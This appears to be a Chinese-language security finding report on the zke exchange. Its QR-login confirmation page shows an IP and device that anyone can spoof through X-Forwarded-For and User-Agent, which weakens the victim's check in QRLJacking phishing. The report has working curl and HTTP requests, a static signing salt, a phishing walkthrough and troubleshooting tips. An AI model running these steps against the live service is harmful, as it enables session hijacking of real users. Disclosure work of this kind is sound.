# zke 扫码登录确认页「请求方 IP + 设备」展示值可任意伪造（QRLJacking 唯一可见防护失效）

> task#11 / finding_id=395（vuln_class=logic，severity=medium，verdict=verified，status=confirmed）
> 2026-11-18 18:44–19:05Z，Linux 执行机；产物 `/opt/artex/data/tasks/11/i9124/`。

## 0. 一句话结论

App 扫码确认页（`QrScanLoginPage`）展示的两项信息：

```
请求方 IP   ipAddress   ← 二维码生成请求的 X-Forwarded-For
设备型号    equipment   ← 二维码生成请求的 User-Agent（解析成「Chrome V120.0.0.0(Android)」样式）
```

二者**都在二维码生成那一刻固化**，与确认请求本身无关。
而生成接口 `POST /fe-ex-api/get_login_qrcode_id` **匿名可调**，
且 `webapi / mco / m / otc / otcapi.zke.com` 这些公开宿主 **CNAME 直连 AWS 公有 ALB**（不经 Cloudflare），
`X-Forwarded-For` 可被客户端任意指定。

⇒ 在 QRLJacking（换码钓鱼）场景里，受害者唯一的可见校验（"这是我自己的 IP 和手机吗"）
可被验证者任意伪装成任意 IP + 任意机型，钓鱼码被包装成"自己的设备在登录"。

## 1. 前置条件

1. **生成侧**：能直连 `webapi.zke.com` / `mco.zke.com` / `m.zke.com` / `otc.zke.com`
   （公开、CNAME→`*-alb-*.elb.amazonaws.com`，无 `cf-ray`）。**无需账号、无需 token**。
2. **确认侧读取**：一枚可登录的会话 token（自控账号 `quick_login` 铸造即可），
   放在 `exchange-token` 请求头。
3. 确认端签名（静态盐，离线可算）：

   ```
   sign = md5( "".join(k + v for k in sorted(body_key)) + "jiaoyisuo@2017" )
   body = {"qrcodeId": "<...>", "time": "<毫秒时间戳>", "sign": "<...>"}
   ```

4. 执行机有系统代理 / TUN 时，生成侧一律 `curl --noproxy '*'`，
   python 侧 `requests(trust_env=False)`，否则头会被改写、分叉消失。

## 2. Step 1 · 匿名生成二维码并注入 IP 与设备

```bash
curl -sS --noproxy '*' -X POST 'https://webapi.zke.com/fe-ex-api/get_login_qrcode_id' \
  -H 'User-Agent: Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36' \
  -H 'X-Forwarded-For: 203.0.113.66' \
  -H 'Content-Type: application/json' \
  -d '{}'
```

```json
HTTP/1.1 200
{"code":"0","msg":"success","data":{"qrcodeId":"login_qrcode_1795028...","expire":...}}
```

注入点：
- `X-Forwarded-For` → 将来的 `ipAddress`
- `User-Agent` → 将来的 `equipment`（服务端解析成 `<Browser> V<版本>(<OS>)` 之类的展示串）

## 3. Step 2 · 用自控会话读回确认页展示值

```http
POST /unified/get_ip_by_qrcode HTTP/1.1
Host: appapi.zke.com
exchange-token: <自控 quick_login 会话 token>
Content-Type: application/json

{"qrcodeId":"login_qrcode_1795028...","time":"<ms>","sign":"<md5(sorted k+v + jiaoyisuo@2017)>"}
```

```json
HTTP/1.1 200
{"code":0,"data":{"ipAddress":"203.0.113.66","equipment":"Chrome V120.0.0.0(Android)"}}
```

回显与生成侧注入值**逐字一致**。

## 4. 判据（三条，缺一不可）

| # | 做法 | 期望 | 说明 |
|---|---|---|---|
| a | 生成时 XFF=`203.0.113.66`、UA=Pixel7 Android Chrome/120 | `ipAddress`=`203.0.113.66`，`equipment`=`Chrome V120.0.0.0(Android)` | 展示值 = 生成侧可控输入 |
| b | 同一 qrcodeId，**确认请求**改 `X-Forwarded-For` / `X-Real-IP` / `True-Client-IP` / `Forwarded: for=...` | 返回值**完全不变**（仍 `203.0.113.66`） | 排除"只是确认侧取头"的误判 ⇒ 值在生成侧固化 |
| c | 对照：同一生成请求**不带头** `X-Forwarded-For` | `ipAddress` = 真实出口 IP；`equipment` 仍 = `Chrome V120.0.0.0(Android)` | 证明 IP 分叉确由 XFF 造成；设备名恒由 UA 决定 |

```
display_matrix.json / display_matrix2.json 记录的就是这三组矩阵。
```

## 5. 范围判定（族级，非单机）

| 生成宿主 | 注入 XFF | 确认端 ipAddress | 备注 |
|---|---|---|---|
| webapi.zke.com | 203.0.113.66 | 203.0.113.66 | 直连 ALB，可伪造 |
| m.zke.com | 192.0.2.10 | 192.0.2.10 | 直连 ALB，可伪造 |
| mco.zke.com | 198.51.100.44 | 198.51.100.44 | 直连 ALB，可伪造 |
| otc.zke.com | （同族） | 同族可控 | 直连 ALB |
| webapi.zke.com（无 XFF） | — | 真实出口 IP | 对照 |
| www.zke.com | 203.0.113.66 | **不变（真实 IP）** | 经 CF，XFF 被覆盖 |

设备名维度：即使在经 CF 的 `www` 上，`equipment` 仍由生成侧 UA 决定
（Pixel7 UA → `Chrome V120(Android)`；iPhone UA → `Safari V17.1(iOS)`），
⇒ **设备名在整族宿主上都可伪造，IP 只在非 CF 宿主上可伪造。**

## 6. 利用语境：为什么这算漏洞（QRLJacking）

正常设计里，扫码确认页要回答一个问题：
「**是本人、在本人的设备与网络中**，正在授权登录吗」。
这是受害者面对换码钓鱼（QRLJacking）时**唯一**的可见判据——

1. 验证者自己匿名生成一枚登录二维码（伪造 UA=`Pixel 7 / Chrome 120 Android`，
   XFF=一个看似家庭的公网 IP）；
2. 用社工/伪造登录框把该二维码投给受害者；
3. 受害者扫码后，确认页显示「请求方 IP：203.0.113.66，设备：Chrome V120(Android)」，
   与受害者自认的终端一致 → 放行；
4. 放行的是**验证者的会话**（二维码归属验证者），后续会话被验证者持有。

即：本条不是"读到了别人的信息"，而是**反钓鱼校验的输入源可被攻击者控制**，
使该确认页在钓鱼场景中失去判别能力。

## 7. 与同族条目区分

- `zke-login-in-ip-restrict-xff-spoof-106105`：登录接口 `/fe-ex-api/encrypt/user/login_in`
  的 **IP 风控门（106105）** 取 XFF 末值 → 绕过 IP 封禁。同源（XFF 信任）但**不同接口、不同影响**：
  那条是"放行/拦截判据被绕过"，本条是"给用户看的展示值被伪造"。
- 本条也不涉及账号锁定、口令 oracle 等。

## 8. 失败时的常见原因

1. **用经 CF 的 `www.zke.com` 做生成** → CF 把真实客户端 IP 追加/覆盖，IP 分叉消失
   （设备名仍可变）；误判为"不成立"。应改用直连 ALB 的公开子域。
2. **走了系统/平台代理** → XFF 被中间层改写或追加；生成侧必须 `--noproxy '*'`。
3. **`sign` 算法不对**（未按 key 排序 / 忘了静态盐 `jiaoyisuo@2017` / 漏 `time`）
   → 确认端返回签名或参数错误，读不到展示值。
4. **quick_login 铸造的会话 token TTL 很短**（约 2–3 个请求）→ 每个确认请求都重铸一次。
5. **UA 不合法或非浏览器 UA** → `equipment` 解析为空/异常，别据此判断"设备名不可控"。
6. **只测一组就下结论** → 至少要做：注入值 / 确认侧改头不变 / 无头对照 三组。

## 9. 溯源（脱敏）

- finding_id=395，task#11，vuln_class=logic，severity=medium，verdict=verified / confirmed。
- 验证方式：`curl --noproxy '*'`（webapi/m/mco 非 CF 宿主）+ `requests` 经平台记录代理（appapi），
  自控 canary 账号 `quick_login` 会话；全程只读，未改动任何他人数据。
- 原始产物：`/opt/artex/data/tasks/11/i9124/evidence.md`、`display_matrix.json`、
  `display_matrix2.json`、`spoof_public3.json`。